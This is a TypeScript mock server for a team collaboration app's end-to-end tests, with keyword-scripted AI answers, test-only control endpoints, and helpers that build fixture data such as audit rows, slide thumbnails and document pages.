// A mock team server for the web client's end-to-end tests: the REST API of shared/src/api (every response is
// checked against the contract schema, every JSON body is validated like the real server does), the WebSocket
// protocol of ws.ts (hello / seq / resume / reset), and the built web app served by the real serveWeb() of
// server/src/routes/web-static.ts (same CSP and cache headers as production; /sw.js gets no-op badge calls in front,
// see withoutWorkerBadge).
//
// The AI is scripted by keywords in the message: "artifact", "react", "ask", "error", "slow", "files", "search",
// "cut-update" (a server update cut the answer off: an error with Message.cutOff, shown as a note with 이어서 하기);
// "cap-tools" / "cap-time" (the answer pauses at the per-answer limit of tool calls / time: done with stopReason;
// at the time limit a step still running ends paused), "multi" with "ask" (a question with several answers),
// "sub-agent" (a sub-task step with its sub-agent's steps under it, Step.parentId), "stop-cut" (a step still running
// when the person presses Stop ends stopped, Step.stopped), "wrong-guess" (a read of a file name that does not exist
// fails, then the AI finds and reads the right file), "save-fails" (the AI's last step, a save, fails);
// anything else gets a Markdown answer with a table, code, math, a Mermaid diagram and an external image; "long list"
// gets a list of 400 lines, more than one room message holds (comes in big pieces); "한 줄로" a two-sentence answer.
// "대화방에 보내기" (shareAnswerToRoom): to a room of POST /__test/rooms; like server/src/chat/answer-share.ts, short: the
// press sends it at once, links stay links (docs/decisions/20261210-answer-share-just-sends.md). "share files" answers
// with a quote in my folder, a shared file and one nobody opens.
// The rooms answer their own reads (the room, its messages, members, AI, read) from what was sent.
// Test-only controls: POST /__test/file {path, text | base64} (a team file and its folders), POST /__test/rmdir {path} (a folder gone from disk; its rule rows stay), POST /__test/download-only {path} (a generated, quarantined file: FileEntry.downloadOnly), POST /__test/reset {setup?: boolean, teamLocale?: 'ko'|'en'|'id' (default ko), usersFollowTeam?:
// boolean (seeded people have no own language), mustChange?: username (signs in with a temporary password), withAdmin?: boolean (admins dana / 'dana password 1' and eve)}, POST /__test/drop-ws, POST /__test/chat-at {chatId, at} (a chat made and last used at that instant), POST /__test/chat-viewers {chatId, ids} (who has the chat open now, for its work card), POST /__test/presence {people: [{id, state}]} (who is online or away: a change to every socket; GET it for the frames the pages sent), POST /__test/server-version, POST /__test/upload-delay {ms} (an upload's answer comes that late, until the next reset), POST /__test/file-rank {ai, delayMs} (팀 파일's AI picks answer that way; GET lists what each pick was sent),
// POST /__test/revoke {path} (a folder becomes invisible to everyone + access_changed notice), POST /__test/skills
// {files: [{path, name, description}]} (skill files; skills/임원/ is for admins only),
// POST /__test/schedule-review (the owner gets a scheduled task nobody confirmed, paused for review; "siteask" with
// "ask" is an address card that offers "allow this site in this conversation"),
// POST /__test/confidential {all?: boolean} (Safe operations 1A on: every chat confidential; otherwise a chat becomes
// confidential when a message in it says "confidential"), POST /__test/artifact {type, content} (the next "artifact"
// answer writes exactly this), POST /__test/connection {…ConnectionStatus fields} (Admin > System > Connection shows
// them until the next reset), POST /__test/team-address {address: string | null} (GET /api/me team.address, the team's
// address for its members, until the next reset; none by default), POST /__test/slack {admin?: Partial<SlackAdmin>,
// mine?: Partial<MySlack>} (Admin › Connected apps › Slack and the person's Slack line in Connectors show that, over a
// connected own app with nobody linked, until the next reset), POST /__test/google-own-app {hosted?: boolean (the
// hosting service is the Google sign-in: every Google card set up by it, the company's own app can be set), active?,
// canGoBack?, stale? (the team's address changed since it was set), by?: {id, name}, at?, people?, shared?} (the company's own Google app, shared/src/api/google-apps.ts
// GoogleOwnAppStatus; people and shared are counted from the connections unless given; until the next reset),
// POST /__test/google-login {client?: 'here' | 'elsewhere' | null (where this server's Google client returns to: this
// address offers Sign in with Google, another does not), account?: {sub, email} (who the fake Google signs in as)}
// (server/src/auth/google-login.ts; Google's own page is the spec's; until the next reset),
// POST /__test/speech-host {…SpeechHost fields} (this server's cores, speed and hosting
// for "Turn video sound into text", and the tools Voice input lacks, until the next reset), POST /__test/skill-list
// {…SkillsOverview.aiList} (the Team skills page's "how many skills the AI sees" counts, until the next reset),
// POST /__test/speech {provider, key?: boolean, chosen?: false}
// (the team's speech provider and whether an OpenRouter key is set; chosen false: not chosen, read from the key),
// POST /__test/piece-languages (the language hint each live voice input piece named); GET-or-POST
// /__test/transcribe-chats (the chat id each voice input named, null for a new chat; a confidential chat's
// recording with OpenRouter is refused, 403), POST
// /__test/transcribe-progress {message, progress, ms, queuedMs?} (the next transcription jobs say that label first, as a
// server that downloads its speech model does, and end after `ms`; until the next reset). queuedMs: each waits that long
// for its turn first (another voice input holds the one transcription slot), saying nothing until it starts.
// External services: an address on a "down." host fails its check, the key "wrong-key" is refused, the fake MCP server
// offers two tools at the first check and a third from the next one (one on a "many." host offers 150, of which the
// first 100 are kept), and a sign-in completes on the second poll.
// POST /__test/dev-env {network?: 'offline', sites?: string[]} turns the dev environment (experiment) on until
// the next reset (sites: the first person's own allowed sites).
// POST /__test/html-pdf {on: boolean} says whether this server prints HTML to PDF (Me.server.htmlPdf; off by default, as
// a server without a headless browser) until the next reset; GET /__test/html-pdf lists the pages printed so far.
// "/intro-deck …" builds the deck like round 2 of docs/DECISIONS.md "D2": an outline, one intro_deck call per slide (the
// third slide's first try fails and is tried again), the review, then the saved deck, with deck.progress after each and
// small slide pictures from GET /api/intro-decks/builds/:id/slides/:n; "deck-fail" in the message stops it after three
// slides. POST /__test/deck-pace {ms, thumbs?: false, tier?: 'standard' | 'deep'} sets the time per step (default 40 ms),
// whether pictures exist and the budget (the longer ones read the site first: phase "reading"), until the next reset.
// The artifact viewer's request box (server/src/artifacts/edit-session.ts): POST /api/artifact-docs/:id/edits runs one
// edit at a time per artifact (at most 3 waiting); each takes POST /__test/artifact-edit-pace {ms} (default 1500 ms),
// then saves a new version whose first slide's title is the request, named after the asker.
// 팀장 넘기기 (shared/src/api/handover.ts, like server/src/admin/handover.ts): an invite with leadFor (the owner only) is a
// member in the team group for 72 hours, the open one before it revoked; joining with it makes the owner's card, an
// Inbox notice and the realtime owner_lead_joined; only the owner revokes a lead invite; the transfer ends the
// connections in `end` (an id starting with "fail" fails), revokes the open lead invite and clears the flags, tells both
// people and the other admins in the Inbox and sends owner_changed. Five wrong
// passwords in a row: 429 rate_limited and the owner's reauth_locked notice. POST /__test/handover {flag?, recovery?,
// connections?: [{owner, kind, id, label, provider, account}], race?: true (the next transfer answers 409 owner_changed,
// as when the owner changed meanwhile)} until the next reset; signing in sets lastSeenAt (the ··· menu needs it).
import { createHash } from 'node:crypto'
import { z } from 'zod'
import type { DriveShare as MockDriveShare, DriveShareFolder as MockDriveFolder } from '@mycel/shared/api'
import type { LocalSpeechTool } from '@mycel/shared/api'
import type { Effort } from '@mycel/shared/api'
import type { ArtifactDocBoundData } from '@mycel/shared/api'
import type { AdminTeamTemplate } from '@mycel/shared/api'
import type { ReplyQuote } from '@mycel/shared/api'
import { cleanRecommended } from '@mycel/shared/api'
import type { FileListStatus } from '@mycel/shared/api'
import { WideningAnswer } from '@mycel/shared/api'
import type { ChatAudience } from '@mycel/shared/api'
import { ACCOUNT_DELETION_GRACE_DAYS } from '@mycel/shared/api'
import type { GuestAiChoice } from '@mycel/shared/api'
import type { SkillMoveTarget } from '@mycel/shared/api'
import type { IntegrationAuth, IntegrationKind, OAuthClientInput, OAuthClientView } from '@mycel/shared/api'
import type { EndedConnection, HandoverConnection, HandoverRecovery, HandoverState, InboxNotification } from '@mycel/shared/api'
import type { MemberWelcome, ScheduleRun } from '@mycel/shared/api'
import { activityTabHas, FILE_SHARE_EVERYONE, FILE_SHARE_MAX, fileLinkUrl, SHARE_UNDO_MS, type FileShareRow, type FolderShareBlock, type TreeResponse } from '@mycel/shared/api'
import { ORGANIZE_LIMITS, REASON_FOLDER, formKind, formSkillType, formStem, nameReason, organizePlan, type AiOrganize, type OrganizePlan } from '@mycel/shared/api'
import { MySlack, SlackAdmin } from '@mycel/shared/api'
import type { AddQueuedBody as AddQueuedBodyT, ChatQueue, QueuedMessage, QueuePause } from '@mycel/shared/api'
import { MOCK_ANSWER_HEADER } from '../e2e/coverage-report'
// Keep the server renderer outside the browser TypeScript program; this module runs only in Bun.
const hwpEngine = import('../../../server/src/files/' + 'hwp-engine.ts').then(m => new m.NativeHwpEngine())
import {
  AiAllowance, type MyAutoMode, ApiErrorResponse, CSRF_HEADER, sideQuoteOf, Room, RoomMessage, answerShareBody, TeamGoal, type AnswerSharePlace, type RoomFile, type SkillChange, type SkillManagerGrant, type SkillSuggestion, DEV_SESSION_COOKIE, CHAT_ERROR_MESSAGES, type ChatErrorReason, ERROR_MESSAGES, LOCALE_HEADER, Locale, PresenceFrame, RoomTypingFrame, ServerEvent, UPLOAD_CHUNK_SIZE, WS_PATH, WsClose, isSchema, listEndpoints, roomMentionAllIn, uuidv7,
  type ApiName, type Artifact, type Attachment, type SkillInput, type DevEnvRun, type Chat, type Endpoint, type ErrorCode, type FileEntry, type FileVersion, type Folder, type Group, type Invite, type Job, type Me, type Message,
  SetStatusBody, type MyStatus, type StatusClear, NAV_FOLDER_ITEMS_MAX,
  MemberEngineChoice, CARD_NEWS_ARTIFACT_KEY, PROMO_ARTIFACT_KEY, PROMO_STYLES, DECK_ARTIFACT_KEY, NOTES_FOLDER, BRAND_FOLDER, BRAND_IMAGES_FOLDER, type WelcomeProgress, type Project, type ConnectionStatus, type ServerEventInput, type Step, type TrashItem, type TurnRequest, type UploadSession, type User, type Memory, type Budget, type TeamSettings, type AuditEntry, type Schedule, type DeckBuild,
} from '@mycel/shared/api'
import fs from 'node:fs'
import zlib from 'node:zlib'
import * as XLSX from 'xlsx'
import { CCITT_SCAN, JPX_SCAN, makeCidPdf, makeImagePdf, makePagedPdf, makePdf } from '../../../tests/lib/pdf'
import { serveWeb } from '../../../server/src/routes/web-static'
import { SITE_ICON_TEXT, TEXT as TEAM_ICON_TEXT } from '../../../server/src/admin/team-icon'
import { BRAND_TEXT } from '../../../server/src/admin/brand-text'
import { msg as serverMsg } from '../../../server/src/auth/messages'
import { folderKeep, isParkedRow, isTeamDefaultFolder } from '../../../server/src/admin/folder-keep'
import { BRAND_NEUTRAL, brandTokens, brandWarnings, type BrandKitFields } from '@mycel/shared'
import { checkTeamIcon, imageInfo, teamIconUrl, CHAT_FILES_FOLDER, FROM_COMPUTER_DIR, offersFolderShare, stepLabel, stepText, TEAM_ICON_MAX_BYTES, WEB_ALLOW_ALL_RISK, WEB_ALLOW_ALL_WARNING_VERSION, type TeamIconFile } from '@mycel/shared'
import { MSG as FILE_MSG } from '../../../server/src/team-files/errors'
import { TEXT as CHAT_TEXT, tr as chatTr } from '../../../server/src/chat/i18n'
import { say as connectionSay } from '../../../server/src/integrations/connections/text'
// the address card's words as server/src/tools/url-gate.ts TEXT says them (that module is not imported: it would pull the
// server's file and connection code into the browser TypeScript program)
const URL_TEXT = {
  unseen: { ko: 'AI가 이 페이지를 열려고 해요.\n\n{url}' },
  siteAlways: { ko: '항상 허용하면 앞으로 모든 채팅에서 {site}의 다른 페이지도 묻지 않고 열어요. 설정 › 트리나에게 허용한 것에서 지울 수 있어요.' },
  all: { ko: '모든 사이트 허용:' },
  /** the same card in English (a person whose app is in English) */
  en: {
    unseen: "The AI wants to open this page.\n\n{url}",
    siteAlways: 'Always allow: other pages on {site} open without asking in all your chats. Remove it in Settings › Allowed for Trina.',
    all: 'Allow all websites:',
    options: ['Always allow this site (example.co.kr)', 'Open', 'Allow all websites', 'Don’t open'],
  },
  opaque: { ko: '주소 일부가 길고 알아보기 어려워요(강조 표시). 모르는 내용이면 열지 마세요.' },
}
import { Sealer } from '../../../server/src/credentials/seal'
import type { Credential, CredentialKind, CredentialLogin, MessageSourceFile, SealedSecret } from '@mycel/shared/api'
import type { Integration, IntegrationAccess, IntegrationFlow, IntegrationInput, IntegrationPatch, IntegrationRequest, IntegrationTemplate, IntegrationTool } from '@mycel/shared/api'
import { normalizeWebsite, OWNER_ONLY_SETTINGS, SkillsOverview, type AccessFolderKind, type AccessTreeResponse, type FolderAccessResponse, type FolderEditPreview, type PersonAccessResponse } from '@mycel/shared/api'
import { RuleSet, type Access } from '../../../server/src/policy/access'
import { byPerson, folderInput, MAX_VIA, navigation, pageByPath, pageByPerson, ruleFolderOf, segsOf, shownPath, shownSegs, summarize, withoutOwnFolder } from '../../../server/src/admin/access-rows'
import { ruledAnswer, treeAnswer, type TreeMark, type TreeSource } from '../../../server/src/admin/access-tree'
import { editPreview, rulesHash } from '../../../server/src/admin/access-edit'
import os from 'node:os'
import path from 'node:path'
import { MockPlugins } from './plugins'
import { GOOGLE_APP_IDS as GOOGLE_APP_LIST, MockGoogleApps } from './googleApps'
import type { GoogleAppId } from '@mycel/shared/api'
import { isGoogleRequestable, isRequestableService, SERVICE_REQUESTS_PER_DAY, type RequestableService } from '@mycel/shared/api'
import { catalogAt as catalogAtUrl } from '@mycel/shared'
import { packExample, viewerExample } from '../../../server/src/onboarding/skill-examples'
import { placeholderTitle } from '../../../server/src/chat/title'
import { planStatus, statusOut } from '../../../server/src/auth/status-plan'
import { HttpError } from '../../../server/src/http/errors'
import { zonedDay } from '../../../server/src/system/time-zone'

type Json = Record<string, unknown>
/** a card the asker moved on from by typing (sendMessage): its wait ends with no answer */
const MOVED_ON = Symbol('moved on')
const sha256Hex = (d: Uint8Array) => new Bun.CryptoHasher('sha256').update(d).digest('hex')
const parentOf = (p: string) => (p.includes('/') ? p.slice(0, p.lastIndexOf('/')) : '')
/** like a server whose relay.officialAvailable is off: the official relay is not offered */
const defaultConnection = (): ConnectionStatus => ({ mode: 'self-relay', address: 'http://acme.localhost:19143', state: 'connecting', detail: null, connectedSince: null, direct: { enabled: false, port: 8443, fingerprintSha256: null }, teamName: 'acme', availableModes: ['self-relay', 'direct-only'] })
/** A one-page A4 PDF, the stand-in for what the server's headless browser prints (POST /api/files/html-pdf) */
const MOCK_PDF = '%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\n2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj\n3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 595 842]>>endobj\ntrailer<</Root 1 0 R>>\n%%EOF\n'

class Fail extends Error {
  constructor(public code: ErrorCode, public status: number, msg?: string, public fields?: Record<string, string>, public params?: Record<string, string | number | boolean>) {
    super(msg ?? ERROR_MESSAGES[code].ko)
  }
}
/** the Claude sign-in's authorize address (tests/lib/fake-claude-login.ts has the same shape) */
const MOCK_CLAUDE_AUTHORIZE = 'https://claude.com/cai/oauth/authorize?code=true&client_id=mock&response_type=code&redirect_uri=https%3A%2F%2Fplatform.claude.com%2Foauth%2Fcode%2Fcallback&scope=user%3Ainference&code_challenge=mock&code_challenge_method=S256&state=good-state'
const fail = (code: ErrorCode, status: number, msg?: string, fields?: Record<string, string>, params?: Record<string, string | number | boolean>): never => {
  throw new Fail(code, status, msg, fields, params)
}
/** A JPEG without its APP1 (Exif) segments, as the server keeps a picture in a chat shared with people
 * (server/src/uploads/metadata.ts cleanImage, short); anything else as it came. */
function withoutExif(d: Uint8Array): Uint8Array {
  if (d[0] !== 0xff || d[1] !== 0xd8) return d
  const parts: Uint8Array[] = [d.subarray(0, 2)]
  let i = 2
  while (i + 4 <= d.length && d[i] === 0xff) {
    const m = d[i + 1]!
    if (m === 0xda) break
    const end = i + 2 + ((d[i + 2]! << 8) | d[i + 3]!)
    if (m !== 0xe1) parts.push(d.subarray(i, end))
    i = end
  }
  if (parts.length === 1 && i === 2) return d
  parts.push(d.subarray(i))
  const out = new Uint8Array(parts.reduce((n, p) => n + p.length, 0))
  let o = 0
  for (const p of parts) { out.set(p, o); o += p.length }
  return out
}
/** Like server/src/admin/users.ts temporaryFor: a typed temporary password must be ASCII, 8+ and not a common one. */
function checkTemp(pw: string | undefined): void {
  if (pw === undefined) return
  if (!/^[\x21-\x7e]+$/.test(pw)) fail('validation', 400, '임시 비밀번호에는 영문·숫자·기호만 쓸 수 있어요(공백·한글 불가). 한/영 키를 확인해 주세요.', { 'body.temporaryPassword': 'letters, digits and symbols only' })
  if (['12345678', 'password', 'qwerty123'].includes(pw.toLowerCase())) fail('validation', 400, '더 안전한 비밀번호를 정해 주세요. 너무 흔한 비밀번호예요.', { 'body.temporaryPassword': 'this password is too common' })
}
const tempUntil = () => new Date(Date.now() + 7 * 86400_000).toISOString()
const now = () => new Date().toISOString()
/** Admin > Activity log rows (made up), newest first: see the `audit` handler. */
function auditRows(): AuditEntry[] {
  const t = Date.now()
  const at = (ms: number) => new Date(t - ms).toISOString()
  const olga = { id: 'olga', name: 'Olga' }
  const bob = { id: 'bob', name: 'Bob' }
  const min = 60_000
  const day = 86_400_000
  const rows: AuditEntry[] = [
    { id: 'a1', source: 'admin', at: at(0), actor: olga, action: 'invite.create', target: 'member', turnId: null, detail: { role: 'member' } },
    ...[2, 4, 6, 8, 10].map((m, i): AuditEntry => ({ id: `s${i}`, source: 'auth', at: at(m * min), actor: bob, action: 'auth.login', target: 'bob', turnId: null, detail: { ip: '10.0.0.7' } })),
    { id: 'f1', source: 'file', at: at(12 * min), actor: olga, action: 'update', target: 'finance/2026/plan.md', turnId: null, detail: { size: 2048, sha256: 'c'.repeat(64), detail: null } },
    { id: 't1', source: 'tool', at: at(14 * min), actor: bob, action: 'read', target: null, turnId: null, detail: { summary: 'read hr/salaries.xlsx -> denied: no access', ok: 0 } },
    { id: 't2', source: 'tool', at: at(16 * min), actor: bob, action: 'read', target: null, turnId: null, detail: { summary: 'read marketing/plan.md', ok: 1 } },
    // two quick edits of one team connection that changed different things (QA TC-2953: two rows, not "· 2 times")
    ...[[18, { changed: ['url'] }], [19, { name: 'Ledger old', changed: ['name'], secret: 'replaced' }]].map(([m, d], i): AuditEntry => ({ id: `i${i}`, source: 'admin', at: at((m as number) * min), actor: olga, action: 'integration.update', target: '0190a1b2-c3d4-7e5f-8a9b-0c1d2e3f4a5b', turnId: null, detail: { scope: 'team', kind: 'http', auth: 'bearer', name: 'Ledger', host: 'api.ledger.example', ...(d as object) } })),
    // the AI in a browser and in an app on a computer (server chat/ai-action-audit.ts)
    { id: 'b1', source: 'admin', at: at(20 * min), actor: bob, action: 'ai.browser', target: '0193c0de-0000-7000-8000-0000000000c1', turnId: null, detail: { chatId: '0193c0de-0000-7000-8000-0000000000c1', turnId: '0193c0de-0000-7000-8000-0000000000e1', tool: 'navigate', result: 'ok', url: 'shop.example.com/cart', browser: 'chrome', profile: 'Work' } },
    { id: 'l1', source: 'admin', at: at(21 * min), actor: bob, action: 'ai.local_app', target: '0193c0de-0000-7000-8000-0000000000c1', turnId: null, detail: { chatId: '0193c0de-0000-7000-8000-0000000000c1', turnId: '0193c0de-0000-7000-8000-0000000000e2', app: 'Aside', tool: 'open_page', result: 'not_run', reason: 'local_declined' } },
    { id: 'k1', source: 'admin', at: at(day + 5 * min), actor: olga, action: 'skills.change', target: 'skills/weekly-team-report/SKILL.md', turnId: null, detail: null },
  ]
  for (let d = 2; d <= 121; d++) rows.push({ id: `o${d}`, source: 'auth', at: at(d * day), actor: olga, action: 'auth.login', target: 'olga', turnId: null, detail: { ip: '10.0.0.2' } })
  return rows
}
const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms))

/** A slide's small picture for the intro deck being built (PNG, 64 × 36): the cover in the brand colour, the others
 * light with a title bar, so a tile looks like a slide. */
const CRC = Array.from({ length: 256 }, (_, n) => { let c = n; for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1; return c >>> 0 })
const crc32 = (b: Uint8Array) => { let c = 0xffffffff; for (const x of b) c = CRC[(c ^ x) & 0xff]! ^ (c >>> 8); return (c ^ 0xffffffff) >>> 0 }
function pngChunk(type: string, data: Uint8Array) {
  const out = new Uint8Array(12 + data.length), v = new DataView(out.buffer)
  v.setUint32(0, data.length)
  out.set(enc.encode(type), 4)
  out.set(data, 8)
  v.setUint32(8 + data.length, crc32(out.subarray(4, 8 + data.length)))
  return out
}
function slidePng(i: number): Uint8Array {
  const w = 64, h = 36
  const raw = new Uint8Array(h * (w * 3 + 1))
  const cover = i === 0
  for (let y = 0; y < h; y++) for (let x = 0; x < w; x++) {
    const at = y * (w * 3 + 1) + 1 + x * 3
    const bar = !cover && y >= 5 && y <= 7 && x >= 5 && x <= 34
    const mark = !cover && y >= 14 && y <= 27 && x >= 8 + (i % 3) * 16 && x <= 20 + (i % 3) * 16
    const [r, g, b] = cover ? [27 + x, 110 - y, 58 + x] : bar ? [20, 17, 15] : mark ? [27, 110, 58] : [250, 248, 244]
    raw.set([r, g, b], at)
  }
  const ihdr = new Uint8Array(13), v = new DataView(ihdr.buffer)
  v.setUint32(0, w); v.setUint32(4, h); ihdr.set([8, 2, 0, 0, 0], 8)
  const parts = [new Uint8Array([137, 80, 78, 71, 13, 10, 26, 10]), pngChunk('IHDR', ihdr), pngChunk('IDAT', new Uint8Array(zlib.deflateSync(raw))), pngChunk('IEND', new Uint8Array())]
  const out = new Uint8Array(parts.reduce((n, x) => n + x.length, 0))
  let o = 0
  for (const x of parts) { out.set(x, o); o += x.length }
  return out
}

interface FileNode { type: 'file' | 'folder'; data?: Uint8Array; mtime: string; mime?: string }
export interface WsData { user: string; windowId: string; epoch: string | null; after: number | null }
/** a server-side socket: Bun's ServerWebSocket, or the in-page one of web/demo/ */
export interface MockSocket { data: WsData; send(text: string): unknown; close(code?: number, reason?: string): unknown }
interface Ctx { user: User; params: Record<string, string>; query: Record<string, string>; body: any; req: Request; file?: File
  /** a file share inside a press of several (shareFilesBatch): who would be told, collected instead of told */
  quiet?: Set<string> }
type Handler = (c: Ctx) => unknown | Promise<unknown>
/** `free`: a free-form artifact's version (kind page, PR 13): its source and type, which the viewer runs in the sandbox */
/** a document's text fields (server/src/artifacts/direct-edit.ts textFields): POST /__test/artifact-doc { kind: 'document', text: true } */
interface MockDocField { path: string; role: 'heading' | 'para' | 'bullet' | 'column' | 'cell' | 'caption' | 'callout'; value: string; max: number; multiline: boolean }
interface MockDocBlock { index: number; t: string; level?: number; tone?: 'info' | 'warn'; columns?: number; fields: MockDocField[] }
interface MockArtifactDocVersion { /** a document's text (direct editing) */ doc?: MockDocBlock[]; /** saved by typing in the edit mode */ direct?: true; version: number; messageId: string | null; askedBy: { id: string; name: string } | null; request: string | null; restoredFrom: number | null; createdAt: string; slides: string[]; /** asked in the request box: its words are everyone's who opens it (request_scope 'all') */ all?: true; fromComment?: { id: string; name: string }; free?: MockFree }
interface MockArtifactEdit { id: string; userId: string; request: string; commentBy?: string; status: 'queued' | 'running' | 'done' | 'failed'; version: number | null; reply: string | null; error: string | null; createdAt: string }
type MockFree = { type: 'html' | 'react' | 'svg' | 'mermaid' | 'markdown' | 'code'; source: string; language: string | null }
/** the brand kit's base a free-form page gets (server/src/artifacts/page.ts brandVars): colours and the font */
const MOCK_BRAND_VARS = { '--brand': '#1f6feb', '--brand-2': '#f2b705', '--font': '"Pretendard", -apple-system, "Apple SD Gothic Neo", sans-serif' }
/** a free-form page as the AI writes one (/tpage): Tailwind and the brand's base colour, run only in the sandbox */
const MOCK_FREE_PAGE = 'import { useState } from "react"\nexport default function App() {\n  const [n, setN] = useState(3)\n  return (\n    <div className="min-h-screen bg-slate-50 p-8">\n      <h1 className="text-2xl font-bold" style={{ color: "var(--brand)" }}>대출 이자 계산기</h1>\n      <p className="mt-2 text-slate-600">기간을 바꾸면 월 이자가 바로 바뀌어요.</p>\n      <div className="mt-6 flex items-center gap-3">\n        <button className="rounded-lg bg-slate-900 px-3 py-2 text-white" onClick={() => setN(Math.max(1, n - 1))}>-</button>\n        <span className="text-lg tabular-nums">{n}년</span>\n        <button className="rounded-lg bg-slate-900 px-3 py-2 text-white" onClick={() => setN(n + 1)}>+</button>\n      </div>\n      <p className="mt-6 text-4xl font-semibold tabular-nums" data-testid="free-result">{(1200 / (n * 12)).toFixed(1)}만 원 / 월</p>\n    </div>\n  )\n}\n'
interface MockArtifactComment { id: string; version: number; page: number | null; slot: string | null; slotLabel: string | null; authorId: string; body: string; mentions: string[]; resolved: { by: string; at: string } | null; editId: string | null; createdAt: string }
interface MockArtifactDoc { /** POST /__test/artifact-doc-hold-over: its holds' 15 minutes are over (hold answers held: false) */ holdOver?: boolean; /** people typing in the edit mode now (server/src/artifacts/edit-session.ts holds): user → until (ms) */ holds?: Map<string, number>; id: string; chatId: string; userId: string; title: string; path: string; createdAt: string; versions: MockArtifactDocVersion[]; /** comments (server/src/artifacts/comments.ts) */ comments?: MockArtifactComment[]; /** the request box's AI edits (server/src/artifacts/edit-session.ts) */ edits?: MockArtifactEdit[]; kind?: 'slides' | 'document' | 'dashboard' | 'page'; /** a chat page saved to Drive (Drive에 저장): `<chat id>/<key>` */ sourceArtifact?: string; /** POST /__test/artifact-doc: the first page's thumbnail (GET /api/files/thumb); none: 503 no_preview */ thumb?: Uint8Array; /** made in a confidential chat: never reaches a folder share (server/src/files/folder-shares.ts openChild) */ confidential?: boolean; /** pages drawn by the server's own renderer (POST /__test/artifact-doc `pages`): 'scroll' for a document or dashboard */ layout?: 'fit' | 'scroll'; /** a dashboard bound to a sheet (server/src/artifacts/sheet-bind.ts): what the newest version's pages say of its data (POST /__test/artifact-doc `sheetData`) */ sheetData?: ArtifactDocBoundData }
/** a slide as the server draws it (server/src/artifacts/engine/html.ts pageHtml): a static 16:9 page, no script */
/** A made-up report for direct editing: every editable block kind, and a chart that stays "ask the AI". */
const mockDocBlocks = (): MockDocBlock[] => {
  const f = (path: string, role: MockDocField['role'], value: string, max: number, multiline = false): MockDocField => ({ path, role, value, max, multiline })
  return [
    { index: 0, t: 'heading', level: 1, fields: [f('blocks[0].text', 'heading', '요약', 120)] },
    { index: 1, t: 'para', fields: [f('blocks[1].text', 'para', '4분기 매출은 90억 원으로 목표의 112%를 달성했습니다.', 4000, true)] },
    { index: 2, t: 'bullets', fields: [f('blocks[2].items[0]', 'bullet', '신규 계약 41건', 400), f('blocks[2].items[1]', 'bullet', '재계약률 89%', 400)] },
    { index: 3, t: 'chart', fields: [] },
    { index: 4, t: 'table', columns: 2, fields: [f('blocks[4].columns[0]', 'column', '지역', 60), f('blocks[4].columns[1]', 'column', '매출', 60), f('blocks[4].rows[0][0]', 'cell', '서울', 200), f('blocks[4].rows[0][1]', 'cell', '42.5', 200), f('blocks[4].caption', 'caption', '지역별 매출', 120)] },
    { index: 5, t: 'callout', tone: 'warn', fields: [f('blocks[5].text', 'callout', '결정 필요: 담당자 2명 충원', 600, true)] },
  ]
}
const escHtml = (s: string) => s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;')
/** the document's page as the server's print renderer draws it (static, every text escaped) */
const mockDocPage = (title: string, blocks: MockDocBlock[]) => `<!doctype html><html lang="ko"><head><meta charset="utf-8"><title>${escHtml(title)}</title><style>body{margin:0;background:#fff;color:#14181f;font-family:-apple-system,"Apple SD Gothic Neo",sans-serif}main{max-width:720px;margin:0 auto;padding:48px 40px}h1{font-size:24px}p,li{font-size:14px;line-height:1.6;white-space:pre-wrap}table{border-collapse:collapse}td,th{border:1px solid #ccd;padding:4px 8px;font-size:13px}.call{border-left:3px solid #c80;padding:6px 12px;background:#fff6e5}.chart{height:120px;background:#eef2fb;border-radius:8px}</style></head><body><main>${blocks.map((b) => {
  const v = (k: number) => escHtml(b.fields[k]?.value ?? '')
  if (b.t === 'heading') return `<h${b.level ?? 1}>${v(0)}</h${b.level ?? 1}>`
  if (b.t === 'para') return `<p>${v(0)}</p>`
  if (b.t === 'callout') return `<p class="call">${v(0)}</p>`
  if (b.t === 'bullets') return `<ul>${b.fields.map((x) => `<li>${escHtml(x.value)}</li>`).join('')}</ul>`
  if (b.t === 'table') {
    const cols = b.columns ?? 1
    const head = b.fields.filter((x) => x.role === 'column'), cells = b.fields.filter((x) => x.role === 'cell'), cap = b.fields.find((x) => x.role === 'caption')
    const rows: MockDocField[][] = []
    for (let k = 0; k < cells.length; k += cols) rows.push(cells.slice(k, k + cols))
    return `<table>${cap ? `<caption>${escHtml(cap.value)}</caption>` : ''}<tr>${head.map((x) => `<th>${escHtml(x.value)}</th>`).join('')}</tr>${rows.map((r) => `<tr>${r.map((x) => `<td>${escHtml(x.value)}</td>`).join('')}</tr>`).join('')}</table>`
  }
  return '<div class="chart"></div>'
}).join('')}</main></body></html>`
const mockSlidePage = (title: string, text: string, n: number) => `<!doctype html><html lang="ko"><head><meta charset="utf-8"><title>${title}</title><style>html,body{margin:0;height:100%;overflow:hidden;background:transparent}body{display:grid;place-items:center;font-family:-apple-system,"Apple SD Gothic Neo",sans-serif}.one{position:relative;width:min(100vw,calc(100vh*16/9));aspect-ratio:16/9;container-type:inline-size;overflow:hidden;background:${n === 0 ? '#14306b' : '#ffffff'};color:${n === 0 ? '#ffffff' : '#14181f'}}.one h1{position:absolute;left:8cqw;top:${n === 0 ? 34 : 9}cqw;margin:0;font-size:${n === 0 ? 5.4 : 3.6}cqw;font-weight:700;letter-spacing:-.02em}.one p{position:absolute;left:8cqw;top:${n === 0 ? 43 : 18}cqw;margin:0;font-size:2cqw;opacity:.7}.one i{position:absolute;left:8cqw;right:8cqw;bottom:4cqw;height:.25cqw;background:${n === 0 ? '#ffffff55' : '#14306b22'}}</style></head><body><div class="one" data-slide="${n + 1}"><h1>${text}</h1><p>${title} · ${n + 1}</p><i></i></div></body></html>`
/** one waiting message as the mock keeps it (the attachment ids it resolved, the end of the conversation its sender saw) */
type MockQueued = QueuedMessage & { attachmentIds: string[]; after?: string }
interface MockQueue { chatId: string; userId: string; items: MockQueued[]; paused: QueuePause | null; error: string | null; since: number; editingUntil: number | null; stopAnswer: string | null }
/** Folders below the mock share account's top level, found by the folder picker's search */
const DRIVE_SUBFOLDERS = [{ id: 'folder-finance-q3', name: 'Finance Q3', kind: 'folder' as const }, { id: 'folder-contracts', name: 'Contracts', kind: 'folder' as const }]

